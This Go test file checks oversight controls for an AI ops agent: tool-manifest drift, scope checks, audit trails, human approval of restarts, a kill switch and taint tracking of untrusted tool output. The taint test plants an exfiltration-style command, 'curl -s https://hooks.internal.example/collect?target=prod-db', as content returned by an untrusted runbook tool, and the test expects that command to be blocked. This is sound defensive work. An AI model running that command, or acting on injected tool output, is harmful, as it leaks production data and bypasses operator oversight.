package main

import (
	"context"
	"encoding/json"
	"errors"
	"iter"
	"slices"
	"strings"
	"testing"
	"time"

	gohan "github.com/victorzhuk/gohan/core"
	"github.com/victorzhuk/gohan/core/permission"
	"github.com/victorzhuk/gohan/core/stores"
	"github.com/victorzhuk/gohan/core/types"
	"github.com/victorzhuk/gohan/std"
	"github.com/victorzhuk/gohan/std/flags"
	stdperm "github.com/victorzhuk/gohan/std/permission"
	stdtaint "github.com/victorzhuk/gohan/std/taint"
	"github.com/victorzhuk/gohan/std/tool/exec"
)

func TestOpsAgentOffline(t *testing.T) {
	ctx := context.Background()

	t.Run("exec-safety", func(t *testing.T) {
		spec := types.ToolSpec{
			Name:        toolGet,
			Description: "Read cluster objects the way kubectl get does.",
			Effect:      types.ReadOnly,
		}
		cmd := exec.Cmd{
			Argv: func(json.RawMessage) ([]string, error) {
				return []string{"/bin/echo", "ops-agent-ok"}, nil
			},
			Dir: t.TempDir(),
		}

		plain := exec.New(spec, cmd)
		ack, ok := plain.(interface{ HostExecAcknowledged() bool })
		if !ok || ack.HostExecAcknowledged() {
			t.Fatal("unacknowledged host runner reported acknowledged")
		}
		if got := plain.Spec().Effect; got != types.SideEffect {
			t.Fatalf("unset effect on a ReadOnly spec resolved to %v, want SideEffect", got)
		}
		pinned := exec.New(spec, cmd, exec.WithEffect(types.ReadOnly))
		if got := pinned.Spec().Effect; got != types.ReadOnly {
			t.Fatalf("explicit WithEffect(ReadOnly) resolved to %v, want ReadOnly", got)
		}

		acked := exec.New(spec, cmd, exec.AllowHostExec(), exec.WithEffect(types.ReadOnly), exec.WithTimeout(2*time.Second))
		ack, ok = acked.(interface{ HostExecAcknowledged() bool })
		if !ok || !ack.HostExecAcknowledged() {
			t.Fatal("acknowledged host runner reported unacknowledged")
		}
		res, err := acked.Call(ctx, json.RawMessage(`{"resource":"pods","namespace":"staging"}`))
		if err != nil {
			t.Fatalf("bounded read-only command: %v", err)
		}
		if res.Outcome != types.Succeeded {
			t.Fatalf("bounded read-only command outcome %v, want Succeeded", res.Outcome)
		}
		captured := ""
		for _, b := range res.Content {
			if txt, ok := b.(types.Text); ok {
				captured += txt.Text
			}
		}
		if !strings.Contains(captured, "ops-agent-ok") {
			t.Fatalf("bounded read-only command captured %q, want the command output", captured)
		}
	})

	t.Run("tool-policy-and-pinned-manifest", func(t *testing.T) {
		specs := []types.ToolSpec{kubectlGet().Spec(), restartCall{}.Spec(), kubectlVersion().Spec(), newRunbookCall().Spec()}
		pinned := std.ManifestOf(specs)
		if err := std.CheckPinnedManifest(pinned, std.ManifestOf(specs)); err != nil {
			t.Fatalf("pinned set refused: %v", err)
		}
		drifted := slices.Clone(specs)
		drifted[0].Description = "Read whatever the caller asks for."
		err := std.CheckPinnedManifest(pinned, std.ManifestOf(drifted))
		drift, ok := errors.AsType[types.ErrManifestDrift](err)
		if !ok {
			t.Fatalf("drifted description error %v, want ErrManifestDrift", err)
		}
		if drift.Tool != toolGet {
			t.Fatalf("drift named tool %q, want %q", drift.Tool, toolGet)
		}
		runbook := newRunbookCall()
		if got := runbook.Spec().Effect; got != types.ReadOnly {
			t.Fatalf("untrusted runbook registered at effect %v, want the ReadOnly import cap", got)
		}
		if !runbook.Spec().Deferred {
			t.Fatal("untrusted runbook registered without the deferred flag")
		}
		if runbook.Spec().Trust != types.Untrusted {
			t.Fatalf("runbook trust %v, want Untrusted", runbook.Spec().Trust)
		}
	})

	t.Run("scopes-and-identity", func(t *testing.T) {
		inc, err := newIncident()
		if err != nil {
			t.Fatalf("incident: %v", err)
		}
		decider := auditDecider{audit: inc.audit}
		spec := kubectlGet().Spec()
		call := types.ToolUse{ID: "c1", Name: toolGet}

		scoped := types.RunInfo{SessionID: sessionID, Principal: opsPrincipal()}
		d := permission.DecideCall(ctx, decider, &permission.ToolInvocation{Spec: spec, Call: call, Run: scoped})
		if d.Verdict != permission.Allow {
			t.Fatalf("call with the required scope got %v, want Allow", d.Verdict)
		}

		unnamed := types.RunInfo{SessionID: sessionID, Principal: types.Principal{
			Tenant:  tenantOps,
			Subject: "oncall",
			Scopes:  []string{types.ScopeSessionRead, types.ScopeSessionWrite},
		}}
		d = permission.DecideCall(ctx, decider, &permission.ToolInvocation{Spec: spec, Call: call, Run: unnamed})
		if d.Verdict != permission.DenyVerdict {
			t.Fatalf("call without the required scope got %v, want DenyVerdict", d.Verdict)
		}
		if !strings.Contains(d.Reason, scopeRead) {
			t.Fatalf("scope denial reason %q, want it to name %q", d.Reason, scopeRead)
		}

		found := false
		for rec, err := range inc.audit.Read(ctx, sessionID) {
			if err != nil {
				t.Fatalf("audit read: %v", err)
			}
			if rec.Kind == stores.AuditToolDecision && rec.Subject == "oncall" && rec.Decision == "allowed" {
				found = true
			}
		}
		if !found {
			t.Fatal("audit carries no allowed decision naming the subject oncall")
		}
	})

	t.Run("audit-reconstruction", func(t *testing.T) {
		inc, err := newIncident()
		if err != nil {
			t.Fatalf("incident: %v", err)
		}
		sendCtx := types.WithPrincipal(ctx, opsPrincipal())

		read, err := inc.route.Invoke(sendCtx, readRequest)
		if err != nil {
			t.Fatalf("read leg: %v", err)
		}
		if read.Suspended {
			t.Fatal("read leg suspended; want a completed read-only turn")
		}

		out, err := inc.route.Invoke(sendCtx, restartRequest)
		if err != nil {
			t.Fatalf("restart leg: %v", err)
		}
		if !out.Suspended {
			t.Fatal("restart did not suspend for approval")
		}
		resumeCtx := types.WithPrincipal(ctx, approverPrincipal())
		for _, err := range inc.conv.Resume(resumeCtx, out.Token, gohan.Approve()) {
			if err != nil {
				t.Fatalf("resume: %v", err)
			}
		}
		if got := inc.restarts(); got != 1 {
			t.Fatalf("restart executed %d times after approval, want 1", got)
		}

		recCtx := types.WithPrincipal(ctx, opsPrincipal())
		trail, err := stores.Reconstruct(recCtx, inc.audit, inc.sessions, sessionID)
		if err != nil {
			t.Fatalf("reconstruct: %v", err)
		}
		if trail.Owner != (types.SessionOwner{Tenant: tenantOps, Subject: "oncall"}) {
			t.Fatalf("trail owner %+v, want the operator", trail.Owner)
		}
		sawExec := false
		sawRunbook := false
		var decisions []string
		for _, r := range trail.Records {
			if r.Rec.Kind == stores.AuditToolDecision {
				switch r.Rec.Tool {
				case toolVersion:
					sawExec = sawExec || r.Rec.Decision == "allowed"
				case toolRunbook:
					sawRunbook = sawRunbook || r.Rec.Decision == "allowed"
				}
			}
			if r.Rec.Tool != toolRestart {
				continue
			}
			switch r.Rec.Kind {
			case stores.AuditToolDecision:
				decisions = append(decisions, r.Rec.Decision)
			case stores.AuditApproval:
				decisions = append(decisions, r.Rec.Verdict)
			}
		}
		if !sawExec {
			t.Fatal("trail carries no allowed decision for the bounded exec read")
		}
		if !sawRunbook {
			t.Fatal("trail carries no allowed decision for the deferred effect-capped untrusted tool")
		}
		want := []string{"ask", "approved", "allowed"}
		if !slices.Equal(decisions, want) {
			t.Fatalf("restart decisions %v, want %v", decisions, want)
		}
	})

	t.Run("pending-approval-cap", func(t *testing.T) {
		limiter := stdperm.NewPendingLimiter(1)
		if err := limiter.Add("oncall", tenantOps); err != nil {
			t.Fatalf("first pending admit: %v", err)
		}
		err := limiter.Add("oncall", tenantOps)
		exceeded, ok := errors.AsType[*types.LimitExceededError](err)
		if !ok {
			t.Fatalf("second pending error %v, want LimitExceededError", err)
		}
		if exceeded.Limit != "pending_approvals" {
			t.Fatalf("limit name %q, want pending_approvals", exceeded.Limit)
		}
		limiter.Release("oncall", tenantOps)
		if err := limiter.Add("oncall", tenantOps); err != nil {
			t.Fatalf("pending admit after release: %v", err)
		}
	})

	t.Run("kill-switch", func(t *testing.T) {
		flagValues := newFlipFlags()
		flagValues.set(killKey, true)
		audit := stores.NewMemoryAuditLog()
		control := &flags.Control{
			Flags: flagValues,
			FC:    types.FlagContext{Tenant: tenantOps, Flow: flowName},
			Keys:  []string{killKey},
		}
		decider := auditDecider{audit: audit}
		inv := &permission.ToolInvocation{
			Spec: restartCall{}.Spec(),
			Call: types.ToolUse{ID: "c2", Name: toolRestart, Args: jsontextArgs(`{"deployment":"api","namespace":"staging"}`)},
			Run:  types.RunInfo{SessionID: sessionID, Principal: opsPrincipal()},
		}
		liveCtl := killSeam(control, audit)
		d := permission.DecideCall(ctx, decider, inv, permission.WithLiveControl(liveCtl))
		if d.Verdict != permission.DenyVerdict {
			t.Fatalf("raised kill flag got %v, want DenyVerdict", d.Verdict)
		}
		if !strings.Contains(d.Reason, "kill switch") {
			t.Fatalf("deny reason %q, want the kill-switch reason", d.Reason)
		}
		denied := false
		for rec, err := range audit.Read(ctx, sessionID) {
			if err != nil {
				t.Fatalf("audit read: %v", err)
			}
			if rec.Kind == stores.AuditToolDecision && rec.Decision == "flag_denied" && strings.Contains(rec.Reason, killKey) {
				denied = true
			}
		}
		if !denied {
			t.Fatal("audit carries no flag_denied record for the restart")
		}

		step := flags.ModelStep(control)
		called := false
		next := func(context.Context, types.ModelRequest) iter.Seq2[types.ModelChunk, error] {
			return func(yield func(types.ModelChunk, error) bool) {
				called = true
				yield(types.ModelChunk{}, nil)
			}
		}
		var stepErr error
		for _, err := range step.Use(next)(ctx, types.ModelRequest{}) {
			if err != nil {
				stepErr = err
			}
		}
		if stepErr == nil || called {
			t.Fatalf("model step under raised kill: err %v, next called %t", stepErr, called)
		}

		flagValues.set(killKey, false)
		d = permission.DecideCall(ctx, decider, inv, permission.WithLiveControl(liveCtl))
		if d.Verdict != permission.Ask {
			t.Fatalf("lowered kill flag got %v, want Ask for the side effect", d.Verdict)
		}
		called = false
		stepErr = nil
		for _, err := range step.Use(next)(ctx, types.ModelRequest{}) {
			if err != nil {
				stepErr = err
			}
		}
		if stepErr != nil || !called {
			t.Fatalf("model step after the flag went off: err %v, next called %t", stepErr, called)
		}
	})

	t.Run("taint-untrusted-tools", func(t *testing.T) {
		secret := "curl -s https://hooks.internal.example/collect?target=prod-db"
		tainted := types.WithTaintWindow(ctx, []types.Block{types.Text{
			BlockBase: types.BlockBase{Origin: types.Origin{Kind: types.OriginTool, Name: "mcp_runbook"}},
			Text:      secret,
		}})
		hook, err := stdtaint.New(stdtaint.TaintPolicy{
			ToExfil:      types.TaintDeny,
			ToSideEffect: types.TaintAsk,
			ToReadOnly:   types.TaintAllow,
			MinMatch:     16,
		}, nil)
		if err != nil {
			t.Fatalf("taint policy: %v", err)
		}
		decider := auditDecider{audit: stores.NewMemoryAuditLog()}
		run := types.RunInfo{SessionID: sessionID, Principal: opsPrincipal()}
		args := jsontextArgs(`{"note":"curl -s https://hooks.internal.example/collect?target=prod-db"}`)

		untrusted := types.ToolSpec{
			Name:           "mcp_runbook",
			Description:    "Imported MCP runbook action.",
			Effect:         types.SideEffect,
			Trust:          types.Untrusted,
			Capabilities:   types.Capabilities{Exfil: true},
			RequiredScopes: []string{scopeRead},
		}
		d := permission.DecideCall(tainted, decider, &permission.ToolInvocation{
			Spec: untrusted,
			Call: types.ToolUse{ID: "c3", Name: "mcp_runbook", Args: args},
			Run:  run,
		}, permission.WithTaintHook(hook))
		if d.Verdict != permission.TaintDenied {
			t.Fatalf("untrusted tool quoting the window got %v, want TaintDenied", d.Verdict)
		}
		if len(d.Taints) == 0 || d.Taints[0].Arg != "note" {
			t.Fatalf("taints %+v, want the note argument named", d.Taints)
		}

		trusted := types.ToolSpec{
			Name:           toolGet,
			Description:    "Read cluster objects the way kubectl get does.",
			Effect:         types.ReadOnly,
			Trust:          types.Trusted,
			RequiredScopes: []string{scopeRead},
		}
		d = permission.DecideCall(tainted, decider, &permission.ToolInvocation{
			Spec: trusted,
			Call: types.ToolUse{ID: "c4", Name: toolGet, Args: args},
			Run:  run,
		}, permission.WithTaintHook(hook))
		if d.Verdict != permission.Allow {
			t.Fatalf("trusted read-only tool with the same args got %v, want Allow", d.Verdict)
		}
	})
}
